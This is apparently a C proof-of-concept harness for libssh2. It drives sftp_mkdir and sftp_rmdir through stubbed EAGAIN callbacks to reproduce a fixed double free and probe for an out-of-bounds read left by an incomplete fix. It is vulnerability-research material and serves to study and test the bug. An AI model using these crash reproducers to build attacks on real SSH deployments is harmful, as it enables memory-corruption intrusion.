/* sftp_mkdir resume-path harness for libssh2 (b9254798 incomplete-fix hunt)
 * Modes: orig | variant | control
 *   orig    : reproduce the double free that b9254798 fixed (s0 crash / s1 clean)
 *   variant : resume after EAGAIN with a DIFFERENT (longer) path, so the
 *             recomputed packet_len no longer matches the saved
 *             sftp->mkdir_packet allocation -> OOB read in ssh2_transport_send
 *   control : resume after EAGAIN with the SAME path -> must stay clean
 */
#include "libssh2_priv.h"
#include "libssh2_sftp.h"
#include "sftp.h"

#include <errno.h>
#include <stdio.h>
#include <string.h>

static int g_recv_mode;   /* 1: always EAGAIN, 0: EAGAIN then 0 */
static int g_recv_calls;

static LIBSSH2_RECV_FUNC(feed_recv)
{
    (void)socket; (void)buffer; (void)length; (void)flags; (void)abstract;
    g_recv_calls++;
    if(g_recv_mode == 1)
        return -EAGAIN;
    return g_recv_calls > 1 ? 0 : -EAGAIN;
}

static LIBSSH2_SEND_FUNC(feed_send)
{
    (void)socket; (void)buffer; (void)length; (void)flags; (void)abstract;
    return -EAGAIN;
}

static LIBSSH2_SESSION *mk_session(void)
{
    LIBSSH2_SESSION *s = libssh2_session_init();
    s->recv_cb = feed_recv;
    s->send_cb = feed_send;
    s->socket_state = SSH2_SOCKET_CONNECTED;
    libssh2_session_set_blocking(s, 0);
    return s;
}

static void teardown(LIBSSH2_SESSION *s, LIBSSH2_SFTP *f)
{
    s->socket_state = SSH2_SOCKET_DISCONNECTED;
    libssh2_sftp_shutdown(f);
    SSH2_FREE(s, f);
    libssh2_session_free(s);
}

int main(int argc, char **argv)
{
    const char *mode = argc > 1 ? argv[1] : "orig";
    char longpath[512];
    LIBSSH2_SESSION *s;
    LIBSSH2_CHANNEL *c;
    LIBSSH2_SFTP *f;
    int rc;

    memset(longpath, 'a', sizeof(longpath) - 1);
    longpath[sizeof(longpath) - 1] = '\0';

    s = mk_session();
    c = SSH2_CALLOC(s, sizeof(*c));
    f = SSH2_CALLOC(s, sizeof(*f));
    if(!c || !f) {
        fprintf(stderr, "alloc failed\n");
        return 2;
    }
    c->session = s;
    ssh2_list_add(&s->channels, &c->node);
    f->channel = c;
    f->version = 3;

    g_recv_mode = strcmp(mode, "orig") == 0 ? 0 : 1;

    if(strcmp(mode, "orig") == 0) {
        rc = libssh2_sftp_mkdir(f, "/d", 0755);
        fprintf(stderr, "orig: call1 rc=%d mkdir_packet=%p\n",
                rc, (void *)f->mkdir_packet);
        rc = libssh2_sftp_mkdir(f, "/d", 0755);
        fprintf(stderr, "orig: call2 rc=%d mkdir_packet=%p\n",
                rc, (void *)f->mkdir_packet);
        /* no cleanup of mkdir_packet: shutdown frees it; on s0 it is
           already freed -> ASan double-free */
        teardown(s, f);
    }
    else if(strcmp(mode, "variant_rmdir") == 0) {
        /* sibling function with the same "saved buffer + recomputed length"
           pattern (sftp_rmdir was not touched by the fix) */
        rc = libssh2_sftp_rmdir(f, "/d");
        fprintf(stderr, "variant_rmdir: call1 rc=%d rmdir_packet=%p\n",
                rc, (void *)f->rmdir_packet);
        c->local.window_size = 0x10000;
        c->local.packet_size = 0x10000;
        rc = libssh2_sftp_rmdir(f, longpath);
        fprintf(stderr, "variant_rmdir: call2 rc=%d\n", rc);
        f->rmdir_packet = NULL;
        teardown(s, f);
    }
    else if(strcmp(mode, "control_shrink") == 0) {
        /* reverse direction: save a large packet, then resume with a short
           path; every read of the saved buffer stays in bounds -> clean */
        rc = libssh2_sftp_mkdir(f, longpath, 0755);
        fprintf(stderr, "control_shrink: call1 rc=%d mkdir_packet=%p\n",
                rc, (void *)f->mkdir_packet);
        c->local.window_size = 0x10000;
        c->local.packet_size = 0x10000;
        rc = libssh2_sftp_mkdir(f, "/d", 0755);
        fprintf(stderr, "control_shrink: call2 rc=%d\n", rc);
        f->mkdir_packet = NULL;
        teardown(s, f);
    }
    else if(strcmp(mode, "variant") == 0) {
        rc = libssh2_sftp_mkdir(f, "/d", 0755);
        fprintf(stderr, "variant: call1 rc=%d mkdir_packet=%p\n",
                rc, (void *)f->mkdir_packet);
        c->local.window_size = 0x10000;
        c->local.packet_size = 0x10000;
        rc = libssh2_sftp_mkdir(f, longpath, 0755);
        fprintf(stderr, "variant: call2 rc=%d\n", rc);
        teardown(s, f);
    }
    else {
        rc = libssh2_sftp_mkdir(f, "/d", 0755);
        fprintf(stderr, "control: call1 rc=%d\n", rc);
        c->local.window_size = 0x10000;
        c->local.packet_size = 0x10000;
        rc = libssh2_sftp_mkdir(f, "/d", 0755);
        fprintf(stderr, "control: call2 rc=%d\n", rc);
        f->mkdir_packet = NULL;
        teardown(s, f);
    }
    fprintf(stderr, "NO_CRASH mode=%s\n", mode);
    return 0;
}
